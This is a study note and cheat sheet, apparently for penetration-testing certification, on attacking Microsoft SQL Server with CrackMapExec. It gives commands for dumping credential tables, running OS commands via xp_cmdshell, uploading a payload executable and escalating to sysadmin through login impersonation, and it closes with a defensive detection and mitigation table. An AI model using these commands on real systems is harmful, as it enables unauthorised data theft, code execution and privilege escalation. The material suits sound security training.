Here is the simplified, in-depth breakdown of the **MSSQL Enumeration and Attacks** lecture, followed by the structured cheat sheet.

---

### 📖 Part 1: Simplified Lecture Explanation

#### 1. The Big Picture: Why MSSQL is a Goldmine
Finding an open Microsoft SQL Server (MSSQL) port (TCP 1433) during an engagement is a massive win for two reasons:
1. **Data Extraction:** Databases hold the exact sensitive information we are hired to protect (PII, application credentials, business logic).
2. **Remote Code Execution (RCE):** If you have the right privileges, MSSQL has a built-in feature called `xp_cmdshell` that allows you to execute native Windows operating system commands directly through the SQL connection.

#### 2. The Magic Word: `(Pwn3d!)`
When you authenticate to MSSQL using CME, pay close attention to the output. If you see **`(Pwn3d!)`** next to the credentials, it means the user is a **Database Administrator (DBA / sysadmin)**. 
*⚠️ Crucial Distinction:* Being a SQL `sysadmin` does **not** automatically mean you are a Windows Local Administrator. It just means you have total control over the *database engine*. However, a SQL sysadmin has the power to enable `xp_cmdshell`, which lets you run commands as the Windows service account running the database.

#### 3. The Two Main Operations: Queries (`-q`) vs. Commands (`-x`)
* **Execute SQL Queries (`-q`)**: Use standard SQL syntax to explore the database. You can list databases (`SELECT name FROM master.dbo.sysdatabases`), list tables (`INFORMATION_SCHEMA.TABLES`), and dump sensitive data (like application usernames and plaintext passwords).
* **Execute Windows Commands (`-x`)**: Once you have DBA privileges, use this to run OS commands like `whoami`, `ipconfig`, or `dir`. CME handles the complex SQL syntax required to enable and trigger `xp_cmdshell` behind the scenes.

#### 4. File Transfers Without SMB
Usually, to upload or download a file from a Windows machine, you need SMB or WinRM. But if you are a DBA in MSSQL, CME can transfer files directly through port 1433 using SQL features like `OPENROWSET` and `Ole Automation Procedures`.
* **Upload:** `--put-file /local/path C:/remote/path`
* **Download:** `--get-file C:/remote/path /local/path`

#### 5. MSSQL Privilege Escalation (`mssql_priv`)
What if your user is **not** a DBA? You might still be able to escalate privileges within the database itself. MSSQL has a feature called `EXECUTE AS LOGIN`, which allows one user to temporarily impersonate another. If User A has permission to impersonate User B, and User B is a `sysadmin`, you can chain these together.
The `mssql_priv` module automates this in three steps:
1. **`ACTION=enum_priv`**: Finds who you can impersonate or if you have `db_owner` rights.
2. **`ACTION=privesc`**: Automatically executes the impersonation chain and grants your current user the `sysadmin` role.
3. **Exploit**: Run your `-x whoami` or `--put-file` commands.
4. **`ACTION=rollback`**: **(CRITICAL)** Removes the `sysadmin` role from your user to clean up your tracks and return the database to its original state.

*Note: When testing modules like `mssql_priv`, test one user at a time. Multi-user spraying doesn't work well with complex state-changing modules.*

---

### 📋 Part 2: The Cheat Sheet

```markdown
---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "MSSQL"
  - "Databases"
date: "2026-09-03"
status: complete
difficulty: intermediate
---

# MSSQL Enumeration and Attacks

> **🎯 Objective:** Enumerate Microsoft SQL Server databases, extract sensitive data, execute OS commands via `xp_cmdshell`, and escalate database privileges.

---

## 📋 Overview

Microsoft SQL Server (MSSQL) is a high-value target containing sensitive application data and user credentials. Furthermore, if an attacker gains Database Administrator (DBA) privileges, they can leverage the `xp_cmdshell` extended stored procedure to execute native Windows commands, effectively achieving Remote Code Execution (RCE) on the database host.

**Key Concepts:**
- SQL Query Execution (`-q`) vs. OS Command Execution (`-x`)
- The `(Pwn3d!)` DBA Indicator
- File Transfers via Ole Automation (`--put-file` / `--get-file`)
- Database Privilege Escalation (`mssql_priv` module)

---

## 🔍 Phase 1: Discovery & Enumeration

### 1. Execute SQL Queries
Use the `-q` flag to pass standard T-SQL queries.
```bash
# List all databases
crackmapexec mssql <TARGET_IP> -u grace -p 'Inlanefreight01!' -q "SELECT name FROM master.dbo.sysdatabases"

# List tables in a specific database (e.g., core_app)
crackmapexec mssql <TARGET_IP> -u grace -p 'Inlanefreight01!' -q "SELECT table_name from core_app.INFORMATION_SCHEMA.TABLES"

# Dump contents of a specific table
crackmapexec mssql <TARGET_IP> -u grace -p 'Inlanefreight01!' -q "SELECT * from [core_app].[dbo].tbl_users"
```
*Note: Add `--local-auth` if authenticating with a local SQL account rather than a Domain account.*

### 2. File Transfers (Upload/Download)
Transfer files directly through port 1433 without needing SMB.
```bash
# Upload a local file to the target
crackmapexec mssql <TARGET_IP> -u nicole -p 'Pass123!' --local-auth --put-file /local/path/payload.exe C:/Users/Public/payload.exe

# Download a file from the target to your local machine
crackmapexec mssql <TARGET_IP> -u nicole -p 'Pass123!' --local-auth --get-file C:/Windows/System32/drivers/etc/hosts ./hosts.txt
```

---

## 💥 Phase 2: Vulnerability Identification

### Identifying DBA (Sysadmin) Privileges
When authenticating, look for the **`(Pwn3d!)`** indicator in the output. 
```bash
crackmapexec mssql <TARGET_IP> -u nicole -p 'Pass123!' --local-auth
# Output: [+] nicole:Pass123! (Pwn3d!)
```
*Meaning: The user is a SQL `sysadmin`. They can enable `xp_cmdshell` to run OS commands.*

### Identifying Privilege Escalation Paths
If the user is *not* a DBA, check for impersonation (`EXECUTE AS LOGIN`) or `db_owner` chains.
```bash
# Enumerate MSSQL privileges (default action)
crackmapexec mssql <TARGET_IP> -u robert -p 'Inlanefreight01!' -M mssql_priv
```

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: OS Command Execution (Requires DBA)
Use the `-x` flag to execute Windows commands via `xp_cmdshell`.
```bash
crackmapexec mssql <TARGET_IP> -u nicole -p 'Pass123!' --local-auth -x whoami
```
> [!WARNING] Context Execution
> The command runs as the **MSSQL Service Account** (e.g., `NT SERVICE\MSSQLSERVER` or a dedicated domain service account), NOT necessarily the user you authenticated with. This account may not be a Windows Local Administrator.

### Attack Vector 2: Database Privilege Escalation
Use the `mssql_priv` module to escalate a standard user to `sysadmin`.
```bash
# Step 1: Escalate privileges
crackmapexec mssql <TARGET_IP> -u robert -p 'Inlanefreight01!' -M mssql_priv -o ACTION=privesc

# Step 2: Verify DBA status and execute commands
crackmapexec mssql <TARGET_IP> -u robert -p 'Inlanefreight01!' -x whoami
```

---

## 🧠 Phase 4: Post-Exploitation & Cleanup

### Cleaning Up Privileges
**CRITICAL:** If you escalated privileges using `mssql_priv`, you must roll them back to avoid altering the client's environment permanently and to cover your tracks.
```bash
# Step 3: Rollback sysadmin privileges
crackmapexec mssql <TARGET_IP> -u robert -p 'Inlanefreight01!' -M mssql_priv -o ACTION=rollback
```

> [!TIP] Module Limitation
> When using state-changing modules like `mssql_priv`, do **not** use multi-user lists (like `users.txt`). Test one user at a time to ensure the module state tracks correctly.

---

## 🗺️ Exam Mental Model

```text
Authenticate to MSSQL -> Check for (Pwn3d!) -> [If DBA: Execute OS Commands (-x) & Transfer Files] OR [If Not DBA: Run mssql_priv enum -> privesc -> Exploit -> rollback]
```

> [!SUCCESS] MSSQL Rule of Thumb
> Always check for `(Pwn3d!)` first. If you have it, you own the database engine. If you don't, immediately run `mssql_priv` to check for impersonation chains to the `sysadmin` role.

---

## 🛡️ Defensive Perspective

| Attack / Misconfiguration | Detection | Mitigation |
|---|---|---|
| `xp_cmdshell` Execution | SQL Server logs showing `xp_cmdshell` enabled or executed; EDR detecting `sqlservr.exe` spawning `cmd.exe` or `powershell.exe`. | Disable `xp_cmdshell` via `sp_configure`. Run MSSQL service as a low-privileged virtual account. |
| MSSQL Privilege Escalation | Auditing of `EXECUTE AS` statements; unexpected changes to the `sysadmin` server role. | Follow Least Privilege. Do not grant `IMPERSONATE` rights to standard users. Avoid `db_owner` chains. |
| Data Exfiltration via SQL | Unusually large `SELECT` queries; use of `OPENROWSET` or `Ole Automation Procedures`. | Disable `Ole Automation Procedures`. Implement strict network egress filtering on port 1433. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. The `(Pwn3d!)` indicator confirms the user is a SQL `sysadmin` (DBA).
> 2. Use `-q` for SQL queries (data extraction) and `-x` for Windows OS commands (`xp_cmdshell`).
> 3. SQL `sysadmin` privileges do **not** automatically grant Windows Local Administrator rights; you are executing commands as the SQL Service Account.
> 4. File transfers can be done directly over port 1433 using `--put-file` and `--get-file`.
> 5. The `mssql_priv` module can escalate privileges via impersonation, but you **must** use `ACTION=rollback` to clean up afterward.

---

## 🔗 Related Topics

- [[Attacking Common Services: MSSQL]]
- [[Impacket: mssqlclient.py]]
- [[Privilege Escalation: EXECUTE AS LOGIN]]
- [[PowerUpSQL: SQL Server Privilege Escalation]]

---

## 🧪 Practice

- [ ] Authenticate to an MSSQL server and use `-q` to dump a table containing application credentials.
- [ ] Identify a DBA account via the `(Pwn3d!)` indicator and use `-x` to run `whoami` and `ipconfig`.
- [ ] Upload a file using `--put-file` and verify its presence using `-x dir`.
- [ ] Use the `mssql_priv` module to escalate a standard user to `sysadmin`, run a command, and successfully `rollback` the changes.
```